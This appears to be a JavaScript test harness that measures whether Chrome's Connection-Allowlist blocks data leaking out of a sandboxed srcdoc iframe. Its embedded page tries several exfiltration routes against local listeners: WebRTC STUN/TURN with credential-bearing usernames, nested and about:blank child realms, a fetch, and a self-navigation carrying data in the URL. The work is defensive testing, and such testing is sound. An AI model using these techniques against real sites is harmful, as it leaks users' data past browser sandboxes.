// Spike: does Chrome's Connection-Allowlist stop WebRTC (and other exfil) from a sandboxed srcdoc
// report, including from nested child realms? No prelude, no report CSP: this measures the allowlist alone.
import http from 'node:http';
import dgram from 'node:dgram';
import net from 'node:net';

export const APP_PORT = 8123;
export const EXFIL_PORT = 8124;
// One STUN/TURN port per attack so the listener can attribute packets.
export const RTC_PORTS = { direct: 3401, nested: 3402, syncGrab: 3403 };

export const hits = { udp: {}, tcp: {}, http: [] };

for (const [name, port] of Object.entries(RTC_PORTS)) {
  hits.udp[name] = 0;
  hits.tcp[name] = 0;
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => hits.udp[name]++);
  udp.bind(port, '127.0.0.1');
  net
    .createServer((s) => {
      hits.tcp[name]++;
      s.destroy();
    })
    .listen(port, '127.0.0.1');
}

http
  .createServer((req, res) => {
    hits.http.push(req.url);
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.end('ok');
  })
  .listen(EXFIL_PORT, '127.0.0.1');

const rtcTest = `async function rtcTest(W, tag, port) {
  const r = { tag };
  try {
    const pc = new W.RTCPeerConnection({ iceServers: [
      { urls: 'stun:127.0.0.1:' + port },
      { urls: 'turn:127.0.0.1:' + port + '?transport=tcp', username: 'secret-' + tag, credential: 'x' },
    ] });
    r.candidates = []; r.errors = [];
    pc.onicecandidate = (e) => { if (e.candidate) r.candidates.push(e.candidate.type + '/' + e.candidate.protocol); };
    pc.onicecandidateerror = (e) => r.errors.push(e.errorCode + ' ' + e.errorText);
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise((res) => {
      const t = setTimeout(res, 5000);
      pc.onicegatheringstatechange = () => { if (pc.iceGatheringState === 'complete') { clearTimeout(t); res(); } };
    });
    r.gathering = pc.iceGatheringState;
    pc.close();
  } catch (e) { r.threw = String(e); }
  return r;
}`;

const REPORT = `<!doctype html><body><script>
${rtcTest}
const send = (m) => parent.postMessage(m, '*');
const reports = [];
try { new ReportingObserver((rs) => rs.forEach((x) => reports.push(x.type + ':' + JSON.stringify(x.body))), { buffered: true }).observe(); } catch (e) { reports.push('no ReportingObserver'); }
addEventListener('message', (e) => { if (e.data && e.data.fromChild) send({ result: e.data.result }); });
(async () => {
  send({ result: await rtcTest(window, 'direct', ${RTC_PORTS.direct}) });

  // A nested srcdoc child: fresh realm. Runs the same test and posts back.
  const child = document.createElement('iframe');
  child.srcdoc = '<script>' + ${JSON.stringify(rtcTest)} + ';rtcTest(window, "nested", ${RTC_PORTS.nested}).then((r) => parent.postMessage({ fromChild: 1, result: r }, "*"))<\\/script>';
  document.body.append(child);

  // Synchronous grab of an about:blank child's constructor, before any cleanup could run.
  const blank = document.createElement('iframe');
  document.body.append(blank);
  let W; try { W = blank.contentWindow; W.RTCPeerConnection; } catch (e) { send({ result: { tag: 'syncGrab', threw: 'access: ' + e } }); W = null; }
  if (W) send({ result: await rtcTest(W, 'syncGrab', ${RTC_PORTS.syncGrab}) });

  // Plain network exfil (no report CSP in this spike, so only the allowlist can stop it).
  try { await fetch('http://127.0.0.1:${EXFIL_PORT}/fetch-exfil'); send({ result: { tag: 'fetch', ok: true } }); }
  catch (e) { send({ result: { tag: 'fetch', threw: String(e) } }); }

  // A nested child that navigates itself out with data in the URL.
  const nav = document.createElement('iframe');
  nav.srcdoc = '<script>location = "http://127.0.0.1:${EXFIL_PORT}/nav-exfil"<\\/script>';
  document.body.append(nav);

  await new Promise((r) => setTimeout(r, 7000));
  send({ result: { tag: 'reports', reports } });
  send({ done: true });
})();
</script>`;

const js = (v) => JSON.stringify(v).replace(/</g, '\\u003c');

const collector = `<script>
window.__results = []; window.__done = false;
addEventListener('message', (e) => { if (e.data.result) __results.push(e.data.result); if (e.data.done) __done = true; });
</script>`;

const srcdocApp = (attr = '') =>
  `<!doctype html>${collector}<body><script>
const f = document.createElement('iframe');
f.setAttribute('sandbox', 'allow-scripts');
${attr ? `f.setAttribute('connectionallowlist', ${js(attr)});` : ''}
f.srcdoc = ${js(REPORT)};
document.body.append(f);
</script>`;

const loaderApp = (frame) =>
  `<!doctype html>${collector}<body><script>
const f = document.createElement('iframe');
f.setAttribute('sandbox', 'allow-scripts');
f.src = '/${frame}';
addEventListener('message', (e) => { if (e.data === 'ready') f.contentWindow.postMessage({ html: ${js(REPORT)} }, '*'); });
document.body.append(f);
</script>`;

const FRAME = `<!doctype html><body><script>
let report;
addEventListener('message', (e) => {
  if (e.source === parent && e.data.html && !report) {
    report = document.createElement('iframe');
    report.setAttribute('sandbox', 'allow-scripts');
    report.srcdoc = e.data.html;
    document.body.append(report);
  } else if (report && e.source === report.contentWindow) parent.postMessage(e.data, '*');
});
parent.postMessage('ready', '*');
</script>`;

const pages = {
  '/control': { body: srcdocApp() },
  '/opt1-attribute': { body: srcdocApp('()') },
  '/opt2-control': { body: loaderApp('frame-plain') },
  '/opt2-header-frame': { body: loaderApp('frame-allowlisted') },
  '/frame-plain': { body: FRAME },
  '/frame-allowlisted': { body: FRAME, headers: { 'Connection-Allowlist': '()' } },
  '/opt3-header-app': { body: srcdocApp(), headers: { 'Connection-Allowlist': '(response-origin)' } },
};

export const server = http
  .createServer((req, res) => {
    const page = pages[req.url];
    if (!page) return res.writeHead(404).end();
    res.writeHead(200, { 'Content-Type': 'text/html', ...(page.headers ?? {}) });
    res.end(page.body);
  })
  .listen(APP_PORT, '127.0.0.1');

export const scenarios = Object.keys(pages).filter((p) => !p.startsWith('/frame'));
export const resetHits = () => {
  for (const k of Object.keys(RTC_PORTS)) hits.udp[k] = hits.tcp[k] = 0;
  hits.http.length = 0;
};
